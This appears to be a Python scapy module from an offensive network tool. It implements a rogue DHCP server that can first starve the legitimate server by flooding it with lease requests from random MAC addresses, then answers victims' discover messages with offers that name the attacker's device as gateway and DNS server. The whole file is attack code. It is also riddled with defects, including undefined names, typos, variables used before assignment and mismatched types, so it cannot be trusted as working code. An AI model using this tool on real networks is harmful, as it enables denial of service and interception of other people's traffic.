from scapy.layers.inet import IP, UDP
from scapy.layers.dhcp import DHCP, BOOTP
from scapy.all import conf, get_if_hwaddr, AsyncSniffer
from scapy.sendrecv import sr1, sniff, send
from ...utils import utilities, config 
import random
import ipaddress
import secrets
import threading



"""---UTILITY FUNCTIONS---
These are just basic bitch helper functions, not flasy but they work
"""
def check_xid(packet, expected_xid):
    return BOOTP in packet and packet[BOOTP].xid == expected_xid

def generate_random_mac():
    mac = bytearray(random.randbytes(6))
    #Set the unicast and locally administered bits 
    mac[0] |= 0x02 
    mac[0] &= 0xFE 
    #make it a mac string
    return ":".join(f"{byte:02x}" for byte in mac)

def get_shared_hosts(dict_a, dict_b):
    shared_hosts = {}
    #First checks if key is present in second dict, then checks if the value corresponding is the same
    #If so, it adds it to our shared dictionary and returns it 
    for key, val in dict_a.items():
        if key in dict_b:
            if dict_b[key] == val: 
                shared_hosts[key] = val
    return shared_hosts

def offer_to_request(packet):
    #build ether and IP to be broadcast and builds appropriate UDP layer
    packet_base = Ether(dst="ff:ff:ff:ff:ff:ff")/IP(src=null_ip, dst="255.255.255.255")/UDP(sport=68, dport=68)

    bootstrap_layer = acket[BOOTP]
    null_ip = "0.0.0.0"
    preserved_bp_fieldnames = ["chaddr", "xid", "htype", "hlen", "flags",]
    preserved_bp_fields = {}
    #Preserve the necessary fields from our offer packet
    for name in preserved_bp_fieldnames:
        preserved_bp_fields[name] = getattr(bootstrap_layer, name)
    #Set new appropriate fields for DHCPRequest
    new_bp_fields = {"op": 1, "yiaddr":null_ip, "giaddr":null_ip, "siaddr":null_ip, "sname":b"", "file":b""}
    #Combine our two dictionaries and unpack them into a new BOOTP layer 
    new_bootstrap = BOOTP(**(preserved_bp_fields | new_bp_fields)) 
    DHCP_options = [("message-type", "request"), ("server_id", packet[DHCP].getopt("server_id")), ("requested_addr", packet[BOOTP].yiaddr), "end"]
    new_DHCP = DHCP(options=DHCP_options)

    new_request = packet_base/new_bootstrap/new_DHCP

    return new_request



def generate_host_list(number_of_hosts):
    random_mac_set = {"00:00:00:00:00:00"}
    random_xid_set = {1234}
    random_mac = "00:00:00:00:00:0"
    random_xid = 1234
    random_hosts = {}
    for x in  range(available_ips): 
        while random_mac in random_mac_set or random_xid in random_xid_set:
            random_mac = generate_random_mac()
            random_xid = random.getrandbits(32)
            
        random_hosts.add((random_mac, random_xid))
    return random_hosts


"""---PRN/FILTER FUNCTIONS---
These are all our call back functions for scapys sr1, sniff, asyncsniffer, etc 
They take in a packet and return that packet
"""

def detect_discover(packet):
    if packet.haslayer(DHCP) and packet.haslayer(UDP) and packet["UDP"].sport == 68: 
        if ("message-type", 1) in packet[DHCP].options or ("message-type", "discover") in packet[DHCP].options:
            return stop_sniff

def starve_sniff_offack(packet, host_list, acknowledgement_list):
    #Check for malformed packet/outlier thats not talking to us  
    if packet.haslayer(BOOTP) and hasattr(packet[BOOTP], "xid") and hasattr(packet[BOOTP], "chaddr"):
        host_key = packet[BOOTP].chaddr
        host_value = packet[BOOTP].xid
        if host_list[host_key] == host_value and packet.haslayer(DHCP):
            match packet[DHCP].getopt("message-type"):
                case 2 | "offer": 
                    request_packet = offer_to_request(packet)
                    sendp(request_packet)
                case 5 | "acknowledgement":
                    acknowledgement_dict.add(host_key, host_value)

            




"""---FEATURE FUNCTIONS---
Functions that handle optional features like lease starvation and chameleon attacks
The latter of which is a name I 100% made up. Ill find the real name eventually and change it accordingly"""

def dhcp_starve_loop(server, sub, random_discover, random_hosts):
    retry = 0
    acknowledgements = {}
    unanswered_hosts = {}
    while retry < config.DHCP_STARVE_RETRY and unanswered_hosts > 0: 
        utilities.print_info("Initiating DHCP starvation for server at {server_ip} and subnet {subnet}")
        
        response_sniffer = AsyncSniffer(prn= lambda pkt: starve_sniff_offack(pkt, random_hosts, acknowledgements))
        response_sniffer.start()
        target_hosts = random_hosts if len(unanswered_hosts) == 0 else unanswered_hosts 
        for mac, xid in target_hosts.items(): 
            #fill out the bootp info for the hosts 
            random_discover[BOOTP].chaddr = mac
            random_discover[BOOTP].xid = xid
            jitter = random.uniform(0,config.STARVE_JITTER_MAX)
            time.sleep(jitter)
            sendp(random_discover)
        time.sleep(config.DHCP_STARVE_TIMEOUT)
        answered_hosts = get_shared_hosts(random_hosts, acknowledgements)
        if returned_hosts != random_hosts: 
            retry += 1
            retries_left = config.DHCP_STARVE_RETRY - retry
            print(f"{len(returned_hosts)} hosts acknowledged out of {len(random_hosts)}, {retries_left} attempts to remaining...")
            #TODO: populate unasnwered hosts to try those later 





"""---MAIN THREAD/FUNCTION
This is where the party starts ;) The rogue server is spun up and begins listening"""

def start_rogue_dhcp(router_ip=device_ip, server_ip=device_ip, dns_ip=device_ip, interface=conf.iface, lease_time=config.DAY_LEASE, starve=False):
    device_ip = utilities.get_ip(interface)
    subnet = utilities.get_subnetmask(interface)

    if starve:
        utilities.print_info("Attempting to detect legitimate DHCP server...")
        mac_address = None

        try:
            mac_address = config.MAC if config.MAC is not None else get_if_hwaddr(interface)
        except ValueError:
            utilities.print_warnin("Interface could not be found, check your network settings and try again!")
            return "interface_error"

        if mac_address is None or mac_address == "00:00:00:00:00:00":
            utilities.print_warning("MAC address could not be determined, try setting it manually in utils/config.py")
            utilities.print_warning("Skipping DHCP starvation/legitimate server masquerading due to missing mac, continuing with standard rogue DHCP...")
            starve = False

        # We craft a DHCPDISCOVER packet to try and determine the DHCP servers IP
        dhcp_bait = (
            Ether(dst="ff:ff:ff:ff:ff:ff") /
            IP(src="0.0.0.0", dst="255.255.255.255") /
            UDP(src=68, dst=67) /
            BOOTP(
                op=1,
                htype=1,
                hlen=6,
                xid=random.getrandbits(32),
                chaddr=mac_address,
                ciaddr="0.0.0.0",
                yiaddr="0.0.0.0",
            ) /
            DHCP(options=[
                ("message-type", "discover"),
                "end"
            ])
        )

        discover_sniff = sniff(
            filter="udp and (port 67 or port 68)",
            stop_filter=lambda pkt: check_xid(pkt, dhcp_bait[BOOTP].xid)
        )

        server_offer = discover_sniff[-1]

        if server_offer.haslayer("IP"):
            responder_ip = server_offer[IP].src
            server_ip = server_offer[DHCP].getopt("")
            utilities.print_info(f"DHCP server discovered at IP {server_ip}")
        else:
            utilities.print_warning("DHCP server response is malformed, starvation unavailable. Try running the tool again.")
            utilities.print_warning("Proceeding with normal rogue server...")
            starve = False

        if starve:
            # We just reuse the dhcp_bait packet as the packet to be sent in the starvation attack
            # The mac and xids are modified within the main send loop so this is fine, its like a template and saves memory
            net = ipaddress.IPv4Network(f"{server_ip}/{subnet}", strict=False)
            available_ips = net.num_addresses() - 2

            # Per RFC standards 31 and 32 networks have 1 and 2 available hosts respectively
            if net.prefix != 31 and net.prefix != 32 and net.num_addresses > 255:
                utilities.print_warning("This network seems large, if starvation is taking a while try reducing the jitter.")
                utilities.print_warning("You can do this by modifying the STARVE_JITTER_MAX variable in src/utils/config.py")

            random_leases = generate_host_list(available_ips)
            dhcp_starve_loop(server_ip, subnet, dhcp_bait, )

    utilities.print_info("Starting listener for DHCPDISCOVER...")

    captured_packetts = sniff(
        filter="udp and port 67",
        stop_filter=detect_discover
    )

    if captured_packets:
        dhcp_discover = captured_packets[-1]
        utilities.print_info("DHCPDISCOVER detected from host at " + dhcp_discover[IP].src)

        if dhcp_discover[IP].src != "0.0.0.0":
            target_ip = dhcp_discover[IP].src
        else:
            target_ip = "255.255.255.255"

        dhcp_offer = (
            Ether(dst="ff:ff:ff:ff:ff:ff") /
            IP(src=device_ip, dst="255.255.255.255") /
            UDP(sport=67, dport=68) /
            BOOTP(
                op=2,
                xid=dhcp_discover[BOOTP].xid,
                chaddr=dhcp_discover[BOOTP].chaddr,
                yiaddr="192.168.1.100"
            ) /
            DHCP(options=[
                ("message-type", "offer"),
                ("server_id", server_ip),
                ("router", router_ip),
                ("name_server", dns_ip),
                ("subnet_mask", subnet),
                ("lease_time", lease_time),
                "end"
            ])
        )

        utilities.print_info("Sending DHCPOFFER...")
        dhcp_request = srp1(dhcp_offer)